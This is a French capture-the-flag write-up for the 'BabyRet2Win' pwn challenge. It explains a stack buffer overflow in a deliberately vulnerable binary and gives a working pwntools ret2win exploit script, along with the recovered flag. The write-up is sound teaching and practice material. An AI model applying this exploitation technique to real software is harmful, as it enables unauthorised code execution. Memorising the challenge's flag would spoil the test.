# BabyRet2Win — Warmup (pwn)

> There is a function that gives you the flag. Nobody calls it.

**BabyRet2Win** (id 80, catégorie warmup) est un challenge pwn dynamique accessible via `nc warmup-baby-ret2win.challenges.bsides.shellmates.club 12004`. On nous fournit `dist.zip`, qui contient `main.c`, un `Dockerfile` et le binaire `chall`. L'énoncé résume parfaitement la situation : une fonction `win()` existe dans le binaire et affiche le flag, mais aucun chemin normal ne l'appelle. C'est le grand classique du **ret2win** : il va falloir détourner l'adresse de retour d'une fonction vulnérable pour sauter dans `win()`.

## Un binaire, une fonction win que personne n'appelle

Le code fourni dans `main.c` tient en deux fonctions :

```c
static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

static void vuln(void) {
    char name[32];
    printf("Name: ");
    read(0, name, 0x100);
    puts("Bye.");
}
```

`name` fait 32 octets et `read` en lit jusqu'à `0x100` : le débordement de pile est direct et sans détour. `win()`, elle, ouvre `flag.txt`, lit son contenu et l'écrit sur la sortie standard avant de quitter proprement. Il n'y a donc pas besoin de construire un `system("/bin/sh")` ni de fuiter une adresse libc : il suffit de faire sauter l'exécution dans `win()`.

Je vérifie les protections du binaire avec `checksec` :

```text
RELRO: Partial RELRO
Stack: No canary found
NX: Enabled
PIE: No PIE (0x400000)
```

Le point décisif est **No PIE** : les adresses du binaire sont fixes, et l'on peut appeler `win` directement sans avoir à contourner l'ASLR. Pas de canary non plus, donc aucune valeur à fuiter avant d'écraser la pile.

## Où se trouve exactement le débordement

Je récupère les adresses des fonctions avec `nm` :

```text
$ nm -n chall | grep -E ' win| vuln| main'
00000000004011f6 t win
0000000000401267 t vuln
00000000004012af T main
```

Puis je désassemble `vuln` pour confirmer la taille du buffer :

```bash
objdump -d -M intel chall | sed -n '/<vuln>:/,/<main>:/p'
```

La fonction `vuln` réserve `0x20` octets pour `name` (`sub rsp,0x20`), puis `read` lit dans `[rbp-0x20]`. Le layout de la pile est donc :

```text
rbp-0x20  [ name (32 octets)           ]
rbp       [ saved rbp (8 octets)       ]
rbp+0x8   [ adresse de retour (8 octets) ]
```

Il faut donc **40 octets** pour atteindre l'adresse de retour : 32 pour remplir `name`, plus 8 pour écraser le `saved rbp`. C'est le genre d'erreur classique que de s'arrêter à 32 et de voir le programme planter sur un `rbp` corrompu plutôt que dans `win`.

![Ghidra — décompilation de la fonction win()](img/bsides/ghidra-babyret2win.png)

*Capture Ghidra : la fonction `win()` ouvre `flag.txt` et l'envoie sur stdout — il faut donc y sauter.*

## Construire le payload

J'écrase l'adresse de retour par celle de `win` (`0x4011f6`). J'ajoute aussi un gadget `ret` (`0x40101a`) avant `win` pour respecter l'alignement de la pile sur 16 octets. Ici, le test local montre que les deux fonctionnent, mais le gadget `ret` est une bonne habitude : certaines fonctions libc utilisent des instructions `movaps` qui plantent si `rsp` n'est pas aligné au moment de l'appel.

Le payload ressemble donc à ceci :

```python
b"A" * 32            # remplit name
+ p64(0)             # saved rbp (valeur arbitraire)
+ p64(ret_gadget)    # alignement optionnel
+ p64(win)           # adresse de retour -> win()
```

Concrètement, `vuln` termine par `leave` puis `ret`. Le `leave` restaure `rbp` et replace `rsp`, puis le `ret` dépile l'adresse située à `rbp+8` et saute dessus. Comme cette adresse a été remplacée par celle de `win`, le flot d'exécution part directement dans `win`, qui ouvre `flag.txt` et l'écrit sur la sortie standard. Le `ret` supplémentaire ne fait que dépiler un mot de plus avant d'entrer dans `win`, ce qui ajuste l'alignement de la pile.

## Le script d'exploitation

Le script `challenges/warmup/babyret2win/solve.py` automatise l'exploit. Il accepte l'argument `local` pour lancer le binaire fourni dans le dossier, sinon il se connecte au service distant. Les adresses de `win` et du gadget `ret` sont résolues directement depuis l'ELF, puis le payload est envoyé après le prompt `Name: `.

```python
#!/usr/bin/env python3
from pwn import *
import sys, os

context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))
HOST = "warmup-baby-ret2win.challenges.bsides.shellmates.club"
PORT = 12004

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    binpath = "./chall" if local else None
    elf = ELF("./chall", checksec=False)
    win = elf.symbols["win"]
    ret = next(elf.search(asm("ret")))
    if local:
        p = process("./chall")
    else:
        p = remote(HOST, PORT)
    p.recvuntil(b"Name: ")
    # name[32] (rbp-0x20), saved rbp 8 octets, puis adresse de retour
    # ret supplémentaire pour aligner la pile (ABI x86-64) avant win
    payload = b"A" * 40 + p64(ret) + p64(win)
    p.send(payload)
    out = p.recvall(timeout=5)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

Une fois lancé contre le service distant, le script envoie les 40 octets de remplissage suivis du gadget `ret` et de l'adresse de `win`. La sortie attendue est :

```text
Bye.
shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}
```

Le flag récupéré est donc :

```text
shellmates{r3turn_t0_s3nd3r_r3turn_t0_w1n}
```
